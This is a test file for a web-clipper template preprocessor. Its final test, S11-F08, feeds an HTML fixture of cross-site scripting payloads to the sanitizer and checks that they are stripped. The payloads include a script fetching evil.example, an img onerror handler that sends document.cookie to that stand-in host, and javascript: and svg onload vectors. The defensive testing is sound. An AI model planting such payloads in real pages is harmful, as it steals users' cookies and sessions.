import { describe, expect, test } from "bun:test";
import { parseHTML } from "linkedom";
import { resolveDynamicLookup } from "./dynamic-lookup.ts";
import { prepareLiquidTemplate, splitTopLevelPipes } from "./preprocessor.ts";

describe("@inkade/clipper-core templates/preprocessor", () => {
  test("splitTopLevelPipes ignores pipe characters inside quoted filter arguments", () => {
    expect(splitTopLevelPipes('title | replace:"a|b":"c" | default:\'x|y\' | upper')).toEqual([
      "title",
      'replace:"a|b":"c"',
      "default:'x|y'",
      "upper",
    ]);
  });

  test("normalizes Inkade ! negations, AI prompts, colon filter args, and balanced nested stacks", () => {
    const { source } = prepareLiquidTemplate(
      [
        '{% if !author %}{{"Summarize"}}{% else %}{{ author | trim | replace:"a":"b" }}{% endif %}',
        '{% if !hidden %}{% if active %}OK{% endif %}{% endif %}',
      ].join("\n"),
    );

    expect(source).toContain('{% unless author %}{% inkade_prompt "Summarize" %}{% else %}{{ author | trim | replace: "a", "b" }}{% endunless %}');
    expect(source).toContain("{% unless hidden %}{% if active %}OK{% endif %}{% endunless %}");
  });

  test("resolves selector:, selectorHtml:, meta:, and typed schema: lookups once into dynamicScope", () => {
    const { document } = parseHTML(`<!doctype html><html>
      <head>
        <meta name="author" content="Grace Hopper" />
        <meta property="og:site_name" content="Naval Compilers" />
      </head>
      <body>
        <span class="chip">compilers</span>
        <span class="chip">cobol</span>
        <div class="callout"><b>Note</b> text</div>
      </body>
    </html>`);

    const schemaOrgData = [
      { "@type": "WebSite", name: "Ignore Me" },
      { "@type": ["Article", "TechArticle"], headline: "A0 Compiler", author: [{ name: "Grace" }] },
    ];

    const prepared = prepareLiquidTemplate(
      `{{ selector:.chip | join:"," }} | {{ selector:.chip }} | {{ selectorHtml:.callout }} | {{ meta:og:site_name }} | {% if schema:@TechArticle.headline %}{{ schema:@TechArticle.author.name }}{% endif %}`,
      { doc: document, schemaOrgData },
    );

    // Identical lookup (`selector:.chip`) reuses the same synthetic scope key.
    const dynKeys = Object.keys(prepared.dynamicScope);
    expect(dynKeys).toHaveLength(5);
    expect(prepared.dynamicScope[dynKeys[0]!]).toEqual(["compilers", "cobol"]);
    expect(prepared.dynamicScope[dynKeys[1]!]).toBe("<b>Note</b> text");
    expect(prepared.dynamicScope[dynKeys[2]!]).toBe("Naval Compilers");
    expect(prepared.dynamicScope[dynKeys[3]!]).toBe("A0 Compiler");
    expect(prepared.dynamicScope[dynKeys[4]!]).toBe("Grace");
    expect(resolveDynamicLookup("selector:invalid[", { doc: document })).toBe("");
    expect(resolveDynamicLookup("meta:missing", { doc: document })).toBe("");
  });

  test("S11-F08: selectorHtml: lookups strip active markup, event handlers, and script URLs", () => {
    const { document } = parseHTML(`<!doctype html><html><body>
      <div class="content">
        <p>ok</p>
        <script>fetch("https://evil.example/steal")</script>
        <iframe src="https://evil.example/frame"></iframe>
        <object data="https://evil.example/x"></object>
        <embed src="https://evil.example/y" />
        <img src="x" onerror="fetch('https://evil.example/?c='+document.cookie)" />
        <a href="javascript:alert(1)">click</a>
        <a href="https://example.com/fine">fine</a>
        <svg onload="alert(2)"></svg>
      </div>
    </body></html>`);

    const { dynamicScope } = prepareLiquidTemplate(
      "{{ selectorHtml:.content }}",
      { doc: document },
    );
    const raw = String(dynamicScope[Object.keys(dynamicScope)[0]!]);

    // Ordinary formatting survives so the `| markdown` filter keeps working.
    expect(raw).toContain("<p>ok</p>");
    expect(raw).toContain('href="https://example.com/fine"');
    // Nothing executable can reach an external Markdown host.
    expect(raw.toLowerCase()).not.toContain("<script");
    expect(raw.toLowerCase()).not.toContain("<iframe");
    expect(raw.toLowerCase()).not.toContain("<object");
    expect(raw.toLowerCase()).not.toContain("<embed");
    expect(raw.toLowerCase()).not.toContain("<svg");
    expect(raw.toLowerCase()).not.toContain("onerror");
    expect(raw.toLowerCase()).not.toContain("onload");
    expect(raw.toLowerCase()).not.toContain("javascript:");
    expect(raw).not.toContain("evil.example/steal");
  });
});
